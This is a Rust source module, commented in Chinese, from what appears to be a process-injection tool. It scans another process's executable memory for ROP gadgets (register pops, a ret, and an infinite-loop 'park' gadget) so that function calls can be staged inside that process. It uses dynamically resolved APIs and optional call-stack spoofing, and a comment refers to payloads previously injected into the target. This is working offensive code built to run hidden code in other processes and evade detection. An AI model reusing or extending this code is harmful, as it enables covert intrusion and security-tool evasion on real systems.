//! 在目标进程的可执行内存里扫描 gadget

use crate::sys;
use std::ffi::c_void;
use std::mem;

/// `pop <reg>; (pop ...)*; ret`
#[derive(Clone, Copy, Default)]
pub struct Pop {
    pub address: usize,
    /// 目标寄存器之后还跟着几条 pop，链里要补同样多的占位值
    pub extra: usize,
}

#[derive(Clone, Copy, Default)]
pub struct Pops {
    pub rcx: Pop,
    pub rdx: Pop,
    pub r8: Pop,
    pub r9: Pop,
}

#[derive(Clone, Copy)]
pub struct Layout {
    pub ret: usize,
    pub park: usize,
    pub pops: Pops,
    pub frames: [u64; 2],
    pub frame_count: usize,
}

fn decode_pop(bytes: &[u8]) -> Option<(usize, u8)> {
    match *bytes.first()? {
        0x58..=0x5F => Some((1, bytes[0] - 0x58)),
        0x41 => match *bytes.get(1)? {
            0x58..=0x5F => Some((2, bytes[1] - 0x58 + 8)),
            _ => None,
        },
        _ => None,
    }
}

fn pop_extra(bytes: &[u8], mut index: usize) -> Option<usize> {
    let mut extra = 0;
    while let Some((len, _)) = decode_pop(&bytes[index..]) {
        index += len;
        extra += 1;
    }
    if bytes.get(index) == Some(&0xC3) {
        Some(extra)
    } else {
        None
    }
}

/// 遍历已提交、可执行、非 Guard 的区域，逐块交给 scan
fn scan_executable<T>(
    h_process: *mut c_void,
    image_only: bool,
    mut scan: impl FnMut(&[u8], usize) -> Option<T>,
) -> Option<T> {
    let mut info: sys::SystemInfo = unsafe { mem::zeroed() };
    unsafe { crate::dynapi::get_system_info()(&mut info) };

    let mut address = info.minimum_application_address as usize;
    let max = info.maximum_application_address as usize;
    let mut buffer = vec![0u8; 0x10000];

    while address < max {
        let mut mbi: sys::MemoryBasicInformation = unsafe { mem::zeroed() };
        let queried = unsafe {
            crate::dynapi::virtual_query_ex()(
                h_process,
                address as *const c_void,
                &mut mbi,
                mem::size_of::<sys::MemoryBasicInformation>(),
            )
        };
        if queried != mem::size_of::<sys::MemoryBasicInformation>() {
            break;
        }

        let start = mbi.base_address as usize;
        let end = start + mbi.region_size;
        if end <= start {
            break;
        }

        let executable = mbi.protect
            & (sys::PAGE_EXECUTE
                | sys::PAGE_EXECUTE_READ
                | sys::PAGE_EXECUTE_READWRITE
                | sys::PAGE_EXECUTE_WRITECOPY)
            != 0;
        // image_only 时只扫已加载模块（MEM_IMAGE），避开我们自己注入的
        // MEM_PRIVATE 可执行区（section / VirtualAlloc 的载荷会被当成 gadget 扫到，
        // 踩过这个坑：ret 落到上次注入的载荷地址上）。
        let type_ok = !image_only || mbi._type == sys::MEM_IMAGE;
        if mbi.state == sys::MEM_COMMIT
            && executable
            && mbi.protect & sys::PAGE_GUARD == 0
            && type_ok
        {
            let mut current = start;
            while current < end {
                let want = buffer.len().min(end - current);
                let mut got = 0usize;
                let ok = unsafe {
                    crate::dynapi::read_process_memory()(
                        h_process,
                        current as *const c_void,
                        buffer.as_mut_ptr() as *mut c_void,
                        want,
                        &mut got,
                    )
                };
                if ok == 0 || got == 0 {
                    break;
                }
                if let Some(hit) = scan(&buffer[..got], current) {
                    return Some(hit);
                }
                current += got;
            }
        }

        address = end;
    }
    None
}

fn find_ret(h: *mut c_void) -> Option<usize> {
    let scan_one = |image_only: bool| scan_executable(h, image_only, |buf, base| {
        buf.iter().position(|&b| b == 0xC3).map(|i| base + i)
    });
    scan_one(true).or_else(|| scan_one(false))
}

fn find_park(h: *mut c_void) -> Option<usize> {
    let scan_one = |image_only: bool| scan_executable(h, image_only, |buf, base| {
        for i in 0..buf.len() {
            if buf[i] == 0xEB && buf.get(i + 1) == Some(&0xFE) {
                return Some(base + i);
            }
            if buf[i] == 0xE9 && buf.get(i + 1..i + 5) == Some(&[0xFB, 0xFF, 0xFF, 0xFF]) {
                return Some(base + i);
            }
        }
        None
    });
    scan_one(true).or_else(|| scan_one(false))
}

fn find_pops(h: *mut c_void) -> Option<Pops> {
    let scan_one = |image_only: bool| {
    let mut found = Pops::default();
    scan_executable(h, image_only, |buf, base| {
        for i in 0..buf.len() {
            if found.rcx.address == 0 && buf[i] == 0x59 {
                if let Some(extra) = pop_extra(buf, i + 1) {
                    found.rcx = Pop { address: base + i, extra };
                }
            }
            if found.rdx.address == 0 && buf[i] == 0x5A {
                if let Some(extra) = pop_extra(buf, i + 1) {
                    found.rdx = Pop { address: base + i, extra };
                }
            }
            if found.r8.address == 0 && buf[i] == 0x41 && buf.get(i + 1) == Some(&0x58) {
                if let Some(extra) = pop_extra(buf, i + 2) {
                    found.r8 = Pop { address: base + i, extra };
                }
            }
            if found.r9.address == 0 && buf[i] == 0x41 && buf.get(i + 1) == Some(&0x59) {
                if let Some(extra) = pop_extra(buf, i + 2) {
                    found.r9 = Pop { address: base + i, extra };
                }
            }
            if found.rcx.address != 0
                && found.rdx.address != 0
                && found.r8.address != 0
                && found.r9.address != 0
            {
                return Some(found);
            }
        }
        None
    })
    };
    scan_one(true).or_else(|| scan_one(false))
}

/// 一次性找齐 ret / park / 参数 gadget
pub fn discover(h_process: *mut c_void) -> Option<Layout> {
    let pops = find_pops(h_process)?;
    let ret = find_ret(h_process)?;
    let park = find_park(h_process)?;
    let frames = if crate::config::STACK_SPOOF {
        crate::stack::frames(h_process)
    } else {
        Vec::new()
    };
    let mut layout = Layout {
        ret,
        park,
        pops,
        frames: [0; 2],
        frame_count: frames.len().min(2),
    };
    for (i, frame) in frames.iter().take(2).enumerate() {
        layout.frames[i] = *frame;
    }
    Some(layout)
}
